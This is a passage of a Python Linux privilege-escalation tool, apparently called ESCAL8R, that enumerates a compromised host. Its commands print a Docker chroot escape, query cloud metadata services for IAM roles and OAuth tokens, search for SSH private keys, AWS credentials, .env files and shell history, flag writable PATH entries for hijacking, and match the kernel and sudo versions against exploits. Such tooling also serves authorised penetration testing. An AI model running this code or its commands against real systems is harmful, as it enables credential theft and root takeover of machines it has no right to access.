            if docker_ps and "CONTAINER ID" in docker_ps:
                print_finding("CRITICAL", "Can list Docker containers!",
                            "User has docker command access",
                            "docker run -v /:/mnt --rm -it alpine chroot /mnt sh")
                self.results['docker_ps'] = docker_ps

        # Check for docker socket
        docker_sock = "/var/run/docker.sock"
        if file_exists(docker_sock):
            if is_writable(docker_sock):
                print_finding("CRITICAL", "Docker socket is writable!",
                            f"{docker_sock} can be accessed",
                            "Mount host filesystem via docker")
            else:
                print(f"{Colors.CYAN}[*] Docker socket exists: {docker_sock}{Colors.END}")

        # Check for docker group
        groups = run_cmd("groups")
        if "docker" in groups:
            print_finding("CRITICAL", "User is in 'docker' group",
                        "Docker group membership = root equivalent",
                        "docker run -v /:/mnt --rm -it alpine chroot /mnt sh")

    def check_lxc(self):
        """LXC/LXD checks"""
        # Check if in LXC container
        lxc_check = run_cmd("grep -qa container=lxc /proc/1/environ 2>/dev/null && echo 'yes' || echo 'no'")
        if lxc_check == "yes":
            print_finding("HIGH", "Running inside LXC container",
                        "Detected via /proc/1/environ")
            self.results['in_lxc'] = True

        # Check for lxd group
        groups = run_cmd("groups")
        if "lxd" in groups:
            print_finding("CRITICAL", "User is in 'lxd' group",
                        "LXD group membership can lead to root",
                        "https://www.hackingarticles.in/lxd-privilege-escalation/")

        # Check if lxc/lxd is installed
        lxc_version = run_cmd("lxc --version 2>/dev/null")
        if lxc_version:
            print(f"{Colors.BOLD}LXC installed:{Colors.END} {lxc_version}")
            self.results['lxc_version'] = lxc_version

    def check_kubernetes(self):
        """Kubernetes checks"""
        # Check for k8s service account tokens
        k8s_token = "/var/run/secrets/kubernetes.io/serviceaccount/token"
        if file_exists(k8s_token):
            print_finding("CRITICAL", "Kubernetes service account token found!",
                        k8s_token,
                        "Can interact with Kubernetes API")
            self.results['k8s_token'] = k8s_token

        # Check for kubeconfig
        kubeconfig_paths = [
            os.path.expanduser("~/.kube/config"),
            "/etc/kubernetes/admin.conf"
        ]
        for path in kubeconfig_paths:
            if file_exists(path):
                print_finding("HIGH", f"Kubernetes config found: {path}",
                            "May contain cluster credentials")


class CloudEnumerator:
    """Cloud provider metadata detection"""

    def __init__(self):
        self.results = {}

    def detect_cloud(self):
        """Check for cloud provider metadata services"""
        print_header("CLOUD PROVIDER DETECTION")

        self.check_aws()
        self.check_gcp()
        self.check_azure()
        self.check_digitalocean()

        return self.results

    def check_aws(self):
        """AWS EC2/ECS/Lambda detection"""
        # AWS metadata service
        aws_check = run_cmd("curl -s -m 2 http://169.254.169.254/latest/meta-data/ 2>/dev/null", timeout=3)
        if aws_check:
            print_finding("HIGH", "AWS EC2 detected",
                        "Instance metadata service accessible",
                        "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/")
            self.results['cloud'] = 'aws'

            # Try to get IAM role
            iam_role = run_cmd("curl -s -m 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null", timeout=3)
            if iam_role:
                print_finding("CRITICAL", "AWS IAM role credentials accessible!",
                            f"Role: {iam_role}",
                            f"curl http://169.254.169.254/latest/meta-data/iam/security-credentials/{iam_role}")

        # Check for AWS Lambda
        if os.getenv("AWS_LAMBDA_FUNCTION_NAME"):
            print_finding("HIGH", "Running in AWS Lambda",
                        "Lambda environment detected")
            self.results['cloud'] = 'aws_lambda'

        # Check for ECS
        if os.getenv("ECS_CONTAINER_METADATA_URI"):
            print_finding("HIGH", "Running in AWS ECS",
                        "ECS metadata URI available")
            self.results['cloud'] = 'aws_ecs'

    def check_gcp(self):
        """Google Cloud Platform detection"""
        gcp_check = run_cmd("curl -s -m 2 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/ 2>/dev/null", timeout=3)
        if gcp_check:
            print_finding("HIGH", "Google Cloud Platform detected",
                        "GCP metadata service accessible",
                        "curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token")
            self.results['cloud'] = 'gcp'

    def check_azure(self):
        """Azure detection"""
        azure_check = run_cmd("curl -s -m 2 -H Metadata:true http://169.254.169.254/metadata/instance?api-version=2021-02-01 2>/dev/null", timeout=3)
        if azure_check and "azEnvironment" in azure_check:
            print_finding("HIGH", "Microsoft Azure detected",
                        "Azure metadata service accessible",
                        "curl -H Metadata:true http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/")
            self.results['cloud'] = 'azure'

    def check_digitalocean(self):
        """DigitalOcean detection"""
        do_check = run_cmd("curl -s -m 2 http://169.254.169.254/metadata/v1/id 2>/dev/null", timeout=3)
        if do_check and do_check.isdigit():
            print_finding("MEDIUM", "DigitalOcean detected",
                        "DO metadata service accessible")
            self.results['cloud'] = 'digitalocean'


class SoftwareEnumerator:
    """Enumerate installed software and services"""

    def __init__(self):
        self.results = {}

    def enumerate_software(self):
        """Check for interesting installed software"""
        print_header("INSTALLED SOFTWARE")

        self.check_compilers()
        self.check_databases()
        self.check_web_servers()
        self.check_version_control()

        return self.results

    def check_compilers(self):
        """Check for development tools"""
        compilers = {
            'gcc': 'gcc --version',
            'g++': 'g++ --version',
            'python': 'python --version',
            'python3': 'python3 --version',
            'perl': 'perl --version',
            'ruby': 'ruby --version',
            'go': 'go version',
            'javac': 'javac -version'
        }

        found_compilers = []
        for compiler, cmd in compilers.items():
            result = run_cmd(f"which {compiler} 2>/dev/null")
            if result:
                found_compilers.append(compiler)

        if found_compilers:
            print_finding("MEDIUM", "Compilers available",
                        f"Found: {', '.join(found_compilers)}",
                        "Can compile exploits locally")
            self.results['compilers'] = found_compilers

    def check_databases(self):
        """Check for database software"""
        # MySQL
        mysql_ver = run_cmd("mysql --version 2>/dev/null")
        if mysql_ver:
            print(f"{Colors.BOLD}MySQL:{Colors.END} {mysql_ver}")

            # Test default credentials
            mysql_root = run_cmd("mysqladmin -uroot version 2>/dev/null")
            if mysql_root and "Access denied" not in mysql_root:
                print_finding("CRITICAL", "MySQL accessible without password!",
                            "Can connect as root with no password",
                            "mysql -u root")

        # PostgreSQL
        psql_ver = run_cmd("psql --version 2>/dev/null")
        if psql_ver:
            print(f"{Colors.BOLD}PostgreSQL:{Colors.END} {psql_ver}")

        # MongoDB
        mongo_ver = run_cmd("mongo --version 2>/dev/null || mongod --version 2>/dev/null")
        if mongo_ver:
            print(f"{Colors.BOLD}MongoDB:{Colors.END} {mongo_ver[:100]}")

        # Redis
        redis_ver = run_cmd("redis-cli --version 2>/dev/null")
        if redis_ver:
            print(f"{Colors.BOLD}Redis:{Colors.END} {redis_ver}")

    def check_web_servers(self):
        """Check for web servers"""
        # Apache
        apache_ver = run_cmd("apache2 -v 2>/dev/null || httpd -v 2>/dev/null")
        if apache_ver:
            print(f"{Colors.BOLD}Apache:{Colors.END} {apache_ver[:100]}")

            # Check Apache config
            apache_conf_paths = ["/etc/apache2/", "/etc/httpd/"]
            for path in apache_conf_paths:
                if file_exists(path):
                    readable = run_cmd(f"find {path} -readable -type f 2>/dev/null | head -5")
                    if readable:
                        print(f"{Colors.CYAN}[*] Can read Apache configs in {path}{Colors.END}")

        # Nginx
        nginx_ver = run_cmd("nginx -v 2>&1")
        if nginx_ver:
            print(f"{Colors.BOLD}Nginx:{Colors.END} {nginx_ver}")

    def check_version_control(self):
        """Check for version control systems"""
        # Git
        git_ver = run_cmd("git --version 2>/dev/null")
        if git_ver:
            print(f"{Colors.BOLD}Git:{Colors.END} {git_ver}")

            # Look for .git directories
            git_dirs = run_cmd("find / -name .git -type d 2>/dev/null | head -20", timeout=30)
            if git_dirs:
                git_list = git_dirs.split('\n')
                print(f"{Colors.CYAN}[*] Found {len(git_list)} .git directories{Colors.END}")

                # Check for credentials
                for git_dir in git_list[:5]:
                    git_config = f"{git_dir}/config"
                    if file_exists(git_config):
                        config_content = read_file(git_config)
                        if "password" in config_content.lower() or "token" in config_content.lower():
                            print_finding("HIGH", f"Git config may contain credentials",
                                        git_config)


class CredentialHunter:
    """Hunt for credentials and sensitive files"""

    def __init__(self):
        self.results = {}

    def hunt_credentials(self):
        """Search for credentials in common locations"""
        print_header("CREDENTIAL HUNTING")

        self.find_ssh_keys()
        self.find_history_files()
        self.find_config_files()
        self.find_api_keys()
        self.find_backup_files()

        return self.results

    def find_ssh_keys(self):
        """Find SSH private keys"""
        print(f"{Colors.CYAN}[*] Searching for SSH keys...{Colors.END}")

        ssh_keys = run_cmd("find /home /root /etc/ssh -name 'id_rsa' -o -name 'id_dsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' 2>/dev/null", timeout=30)
        if ssh_keys:
            key_list = ssh_keys.split('\n')
            print_finding("HIGH", f"Found {len(key_list)} SSH private key(s)",
                        '\n'.join(key_list[:10]))
            self.results['ssh_keys'] = key_list

        # Check for authorized_keys
        auth_keys = run_cmd("find /home /root -name 'authorized_keys' 2>/dev/null", timeout=30)
        if auth_keys:
            print(f"{Colors.CYAN}[*] Found authorized_keys files:{Colors.END}\n{auth_keys}")

    def find_history_files(self):
        """Find and check command history"""
        print(f"\n{Colors.CYAN}[*] Checking history files...{Colors.END}")

        history_files = run_cmd("find /home /root -name '.*_history' 2>/dev/null", timeout=30)
        if history_files:
            hist_list = history_files.split('\n')
            print(f"{Colors.BOLD}Found {len(hist_list)} history file(s){Colors.END}")

            # Check for passwords in history
            for hist_file in hist_list[:10]:
                if file_exists(hist_file):
                    content = read_file(hist_file)
                    if any(keyword in content.lower() for keyword in ['password', 'passwd', 'pwd', 'mysql', 'ssh']):
                        print_finding("HIGH", f"History file may contain credentials",
                                    hist_file,
                                    "grep -E 'password|passwd|ssh' " + hist_file)

    def find_config_files(self):
        """Find interesting configuration files"""
        print(f"\n{Colors.CYAN}[*] Searching configuration files...{Colors.END}")

        # Database configs
        db_configs = run_cmd("find /var/www /home -name 'database.yml' -o -name 'db.conf' -o -name 'settings.py' 2>/dev/null | head -20", timeout=30)
        if db_configs:
            print_finding("MEDIUM", "Database configuration files found",
                        db_configs)

        # Check for .env files
        env_files = run_cmd("find / -name '.env' -type f 2>/dev/null | head -20", timeout=30)
        if env_files:
            print_finding("HIGH", ".env files found (may contain secrets)",
                        env_files)

    def find_api_keys(self):
        """Search for API keys and tokens"""
        print(f"\n{Colors.CYAN}[*] Searching for API keys...{Colors.END}")

        # AWS credentials
        aws_creds = run_cmd("find /home /root -name 'credentials' -path '*/.aws/*' 2>/dev/null", timeout=20)
        if aws_creds:
            print_finding("CRITICAL", "AWS credentials file found!",
                        aws_creds)

        # Look for common API key patterns in home directories
        key_search = run_cmd("grep -r -E 'api[_-]?key|secret[_-]?key|access[_-]?token' /home /root 2>/dev/null | head -20", timeout=30)
        if key_search and len(key_search) > 50:
            print_finding("MEDIUM", "Potential API keys found in files",
                        "Review files for hardcoded credentials")

    def find_backup_files(self):
        """Find backup files"""
        print(f"\n{Colors.CYAN}[*] Searching for backup files...{Colors.END}")

        backups = run_cmd("find / -name '*.bak' -o -name '*.backup' -o -name '*.old' -o -name '*~' 2>/dev/null | head -30", timeout=30)
        if backups:
            backup_list = backups.split('\n')
            print(f"{Colors.BOLD}Found {len(backup_list)} backup file(s){Colors.END}")

            # Check for sensitive backup files
            for backup in backup_list:
                if any(sensitive in backup.lower() for sensitive in ['passwd', 'shadow', 'ssh', 'key', 'config']):
                    print_finding("HIGH", "Sensitive backup file found",
                                backup)


class EnvironmentEnumerator:
    """Detailed environment variable analysis"""

    def __init__(self):
        self.results = {}

    def enumerate_environment(self):
        """Check environment variables for sensitive data"""
        print_header("ENVIRONMENT VARIABLES")

        env_vars = run_cmd("env")
        if env_vars:
            self.results['env'] = env_vars

            # Check for sensitive variables
            sensitive_keywords = ['password', 'passwd', 'secret', 'key', 'token', 'api']
            for line in env_vars.split('\n'):
                if any(keyword in line.lower() for keyword in sensitive_keywords):
                    print_finding("HIGH", "Sensitive data in environment variable",
                                line.split('=')[0] if '=' in line else line)

        # Check PATH for writable directories
        path = os.getenv('PATH', '')
        if path:
            print(f"\n{Colors.BOLD}PATH:{Colors.END} {path}")
            writable_paths = []
            for p in path.split(':'):
                if p and file_exists(p) and is_writable(p):
                    writable_paths.append(p)

            if writable_paths:
                print_finding("HIGH", "Writable directories in PATH",
                            ', '.join(writable_paths),
                            "Can hijack binaries by placing malicious files in PATH")

        # Check LD_PRELOAD and LD_LIBRARY_PATH
        ld_preload = os.getenv('LD_PRELOAD')
        if ld_preload:
            print_finding("MEDIUM", "LD_PRELOAD is set",
                        f"LD_PRELOAD={ld_preload}")

        ld_library_path = os.getenv('LD_LIBRARY_PATH')
        if ld_library_path:
            print_finding("MEDIUM", "LD_LIBRARY_PATH is set",
                        f"LD_LIBRARY_PATH={ld_library_path}")

        return self.results


# ============================================================================
# EXPLOIT MATCHING ENGINE
# ============================================================================

class ExploitMatcher:
    """Match system configuration against known exploits"""

    def __init__(self, system_results):
        self.system_results = system_results
        self.kernel_db = json.loads(KERNEL_EXPLOITS_DB) if KERNEL_EXPLOITS_DB != "{DATABASE_WILL_BE_EMBEDDED_HERE}" else {}
        self.sudo_db = json.loads(SUDO_EXPLOITS_DB) if SUDO_EXPLOITS_DB != "{DATABASE_WILL_BE_EMBEDDED_HERE}" else {}
        self.matched_exploits = []

    def match_kernel_exploits(self, kernel_string):
        """Match kernel version against exploit database"""
        print_header("KERNEL EXPLOIT SUGGESTIONS")

        kernel_version = extract_kernel_version(kernel_string)
        print(f"{Colors.BOLD}Detected Kernel Version:{Colors.END} {'.'.join(map(str, kernel_version))}\n")

        if not self.kernel_db or 'exploits' not in self.kernel_db:
            print(f"{Colors.YELLOW}[!] Kernel exploit database not loaded{Colors.END}")
            return []

        matched = []
        for exploit in self.kernel_db['exploits']:
            if version_in_range(kernel_version, exploit['kernel_min'], exploit['kernel_max']):
                matched.append(exploit)
                severity = exploit.get('severity', 'medium').upper()
                print_finding(severity,
                            f"{exploit['name']} ({exploit['cve']})",
                            f"{exploit['description']}\\n  Kernel range: {exploit['kernel_min']} - {exploit['kernel_max']}",
                            exploit.get('exploit_url', ''))

        if not matched:
            print(f"{Colors.GREEN}[✓] No known kernel exploits found for this version{Colors.END}")

        self.matched_exploits.extend(matched)
        return matched

    def match_sudo_exploits(self, sudo_version_string, sudoers_content=""):
        """Match sudo version against exploit database"""
        print_header("SUDO EXPLOIT SUGGESTIONS")

        # Parse sudo version from output like "Sudo version 1.9.13p2"
        import re
        version_match = re.search(r'version\s+(\d+\.\d+\.\d+[a-z]?\d*)', sudo_version_string, re.IGNORECASE)

        if not version_match:
            print(f"{Colors.YELLOW}[!] Could not parse sudo version{Colors.END}")
            return []

        sudo_version = version_match.group(1)
        print(f"{Colors.BOLD}Detected Sudo Version:{Colors.END} {sudo_version}\n")

        if not self.sudo_db or 'exploits' not in self.sudo_db:
            print(f"{Colors.YELLOW}[!] Sudo exploit database not loaded{Colors.END}")
            return []

        matched = []
        for exploit in self.sudo_db['exploits']:
            # Check version range
            if 'version_min' in exploit and 'version_max' in exploit:
                # Compare versions (simplified comparison)
                if compare_versions(sudo_version, exploit['version_min']) >= 0 and \
                   compare_versions(sudo_version, exploit['version_max']) <= 0:
                    matched.append(exploit)
                    severity = exploit.get('severity', 'medium').upper()
                    print_finding(severity,
                                f"{exploit['name']} ({exploit.get('cve', 'N/A')})",
                                f"{exploit['description']}\n  Version range: {exploit['version_min']} - {exploit['version_max']}",
                                exploit.get('exploit_url', ''))
            else:
                # Check for config-based exploits (LD_PRELOAD, NOPASSWD, etc.)
                if exploit.get('cve') == 'N/A' and sudoers_content:
                    # These are configuration issues, check separately
                    pass

        # Check for dangerous sudo configurations
        if sudoers_content and 'dangerous_sudo_configs' in self.sudo_db:
            for config in self.sudo_db['dangerous_sudo_configs']:
                pattern = config['pattern']
                if re.search(pattern, sudoers_content, re.MULTILINE):
                    severity = config.get('severity', 'medium').upper()
                    print_finding(severity,
                                f"Dangerous sudo configuration: {config['description']}",
                                f"Pattern detected: {pattern}\n  Exploit: {config.get('exploit', 'N/A')}",
                                "Check sudoers file")

        if not matched:
            print(f"{Colors.GREEN}[✓] No known sudo exploits found for this version{Colors.END}")

        self.matched_exploits.extend(matched)
        return matched

    def match_capability_exploits(self, capabilities_dict):
        """Match capabilities against exploit database"""
        print_header("CAPABILITY EXPLOIT SUGGESTIONS")

        # Load capabilities database
        cap_db = json.loads(CAPABILITIES_DB) if CAPABILITIES_DB != "{DATABASE_WILL_BE_EMBEDDED_HERE}" else {}

        if not cap_db or 'capabilities' not in cap_db:
            print(f"{Colors.YELLOW}[!] Capabilities database not loaded{Colors.END}")
            return []

        matched = []

        # capabilities_dict format: {'/path/to/binary': ['CAP_SETUID', 'CAP_NET_RAW', ...]}
        for binary_path, caps in capabilities_dict.items():
            binary_name = binary_path.split('/')[-1]

            for cap in caps:
                # Strip the =ep suffix if present (e.g., "CAP_SETUID=ep" -> "CAP_SETUID")
                cap_clean = cap.split('=')[0].strip()

                if cap_clean in cap_db['capabilities']:
                    cap_info = cap_db['capabilities'][cap_clean]
                    severity = cap_info.get('severity', 'medium').upper()

                    exploit_hint = cap_info.get('exploit', 'No specific exploit')

                    # Check if there's a specific exploitation template for this binary+capability combo
                    template_key = f"{cap_clean}_{binary_name}"
                    if 'exploitation_templates' in cap_db and template_key in cap_db['exploitation_templates']:
                        template = cap_db['exploitation_templates'][template_key]
                        exploit_hint = template['exploit']

                    print_finding(severity,
                                f"{cap_clean} on {binary_path}",
                                f"{cap_info['description']}\n  Impact: {cap_info['impact']}",
                                exploit_hint)

                    matched.append({'capability': cap_clean, 'binary': binary_path, 'info': cap_info})

        # Check for dangerous capability combinations
        if 'capability_combinations' in cap_db:
            for combo in cap_db['capability_combinations']:
                # Check if any single binary has this combination
                for binary_path, caps in capabilities_dict.items():
                    caps_clean = [c.split('=')[0].strip() for c in caps]
                    if all(req_cap in caps_clean for req_cap in combo['caps']):
                        severity = combo.get('severity', 'critical').upper()
                        print_finding(severity,
                                    f"Dangerous capability combination on {binary_path}",
                                    f"{combo['description']}\n  Capabilities: {', '.join(combo['caps'])}",
                                    combo.get('impact', ''))

        if not matched:
            print(f"{Colors.GREEN}[✓] No exploitable capabilities found{Colors.END}")

        return matched


# ============================================================================
# REPORTING ENGINE
# ============================================================================

class Reporter:
    """Generate final prioritized report"""

    def __init__(self, all_results):
        self.results = all_results
        self.critical_findings = []
        self.high_findings = []
        self.medium_findings = []
        self.low_findings = []

    def generate_summary(self):
        """Generate executive summary"""
        print_header("EXECUTIVE SUMMARY")

        print(f"{Colors.BOLD}Hostname:{Colors.END} {self.results.get('hostname', 'Unknown')}")
        print(f"{Colors.BOLD}Current User:{Colors.END} {self.results.get('current_user', 'Unknown')}")
        print(f"{Colors.BOLD}Kernel:{Colors.END} {self.results.get('kernel', 'Unknown')}\n")

        print(f"{Colors.RED}{Colors.BOLD}CRITICAL Findings:{Colors.END} {len(self.critical_findings)}")
        print(f"{Colors.YELLOW}{Colors.BOLD}HIGH Findings:{Colors.END} {len(self.high_findings)}")
        print(f"{Colors.BLUE}{Colors.BOLD}MEDIUM Findings:{Colors.END} {len(self.medium_findings)}")
        print(f"{Colors.CYAN}{Colors.BOLD}LOW Findings:{Colors.END} {len(self.low_findings)}")


# ============================================================================
# MAIN EXECUTION
# ============================================================================

def main():
    """Main execution flow"""

    # Banner
    print(f"""
{Colors.BOLD}{Colors.RED}
╔═══════════════════════════════════════════════════════════╗
║  ESCAL8R - Unified Linux Privilege Escalation Engine     ║
║  Combining: LinEnum + LinPEAS + AutoLocalPE              ║
╚═══════════════════════════════════════════════════════════╝
{Colors.END}
    """)

    print(f"{Colors.CYAN}[*] Starting enumeration...{Colors.END}\n")

    all_results = {}

    # Phase 1: System enumeration
    sys_enum = SystemEnumerator()
    all_results.update(sys_enum.enumerate_system_info())

    # Phase 2: User enumeration
    user_enum = UserEnumerator()
    all_results.update(user_enum.enumerate_users())
    all_results.update(user_enum.check_sudo_permissions())
    all_results.update(user_enum.check_password_files())

    # Phase 3: File enumeration
    file_enum = FileEnumerator()
    all_results.update(file_enum.find_suid_files())
    all_results.update(file_enum.find_capabilities())
    all_results.update(file_enum.find_writable_files())
    all_results.update(file_enum.check_nfs_and_mounts())

    # Phase 4: Network enumeration
    net_enum = NetworkEnumerator()
    all_results.update(net_enum.enumerate_network())

    # Phase 5: Process enumeration
    proc_enum = ProcessEnumerator()
    all_results.update(proc_enum.enumerate_processes())
    all_results.update(proc_enum.enumerate_cron_jobs())

    # Phase 6: Container detection
    container_enum = ContainerEnumerator()
    all_results.update(container_enum.detect_containers())

    # Phase 7: Cloud provider detection
    cloud_enum = CloudEnumerator()
    all_results.update(cloud_enum.detect_cloud())

    # Phase 8: Software enumeration
    software_enum = SoftwareEnumerator()
    all_results.update(software_enum.enumerate_software())

    # Phase 9: Credential hunting
    cred_hunter = CredentialHunter()
    all_results.update(cred_hunter.hunt_credentials())

    # Phase 10: Environment analysis
    env_enum = EnvironmentEnumerator()
    all_results.update(env_enum.enumerate_environment())

    # Phase 11: Legacy authentication checks
    legacy_auth = LegacyAuthEnumerator()
    all_results.update(legacy_auth.check_legacy_auth())

    # Phase 12: Log and mail file enumeration
    log_mail = LogAndMailEnumerator()
    all_results.update(log_mail.check_logs_and_mail())

    # Phase 13: Additional software detection
    additional_sw = AdditionalSoftwareEnumerator()
    all_results.update(additional_sw.check_additional_software())

    # Phase 14: Temporary files and cache analysis
    temp_cache = TempAndCacheEnumerator()
    all_results.update(temp_cache.check_temp_and_cache())

    # Phase 15: Exploit matching
    exploit_matcher = ExploitMatcher(all_results)

    # Match kernel exploits
    if 'kernel' in all_results:
        exploit_matcher.match_kernel_exploits(all_results['kernel'])

    # Match sudo exploits
    if 'sudo_version' in all_results:
        sudoers_content = all_results.get('sudoers_content', '')
        exploit_matcher.match_sudo_exploits(all_results['sudo_version'], sudoers_content)

    # Match capability exploits
    if 'capabilities' in all_results:
        exploit_matcher.match_capability_exploits(all_results['capabilities'])

    # Phase 16: Generate report
    reporter = Reporter(all_results)
    reporter.generate_summary()

    print(f"\n{Colors.GREEN}{Colors.BOLD}[✓] Enumeration complete!{Colors.END}\n")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}[!] Interrupted by user{Colors.END}")
        sys.exit(0)
    except Exception as e:
        print(f"{Colors.RED}[ERROR] {str(e)}{Colors.END}")
        sys.exit(1)
